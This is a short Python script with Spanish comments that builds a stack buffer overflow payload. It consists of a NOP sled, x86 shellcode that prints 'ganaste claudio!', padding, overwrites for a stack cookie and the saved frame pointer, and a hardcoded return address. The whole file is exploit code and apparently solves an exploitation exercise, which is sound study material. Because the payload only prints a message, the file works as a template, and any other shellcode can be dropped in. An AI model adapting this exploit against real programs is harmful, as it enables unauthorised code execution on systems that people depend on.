#payload.py 
from struct import pack 

#shellcode, imprime ganaste claudio!

shellcode = "\xeb\x11\x59\xb0\x04\x31\xdb\x43\x31\xd2\xb2\x10\xcd\x80\xb0\x01\x4b\xcd\x80\xe8\xea\xff\xff\xff\x67\x61\x6e\x61\x73\x74\x65\x20\x63\x6c\x61\x75\x64\x69\x6f\x21\x0b" 

ret_addr = 0xbffff5a4              #direccion de retorno de buf 

output = "\x90" * 20                        #nop sled
output += shellcode                         #shellcode
output += "A" * (80 - len(output))         #padding
output += "BBBB"                            #lleno de cookie 
output += "CCCC"                            #lleno de ebp
output += pack("<I", ret_addr)              #direccion de retorno

print (output)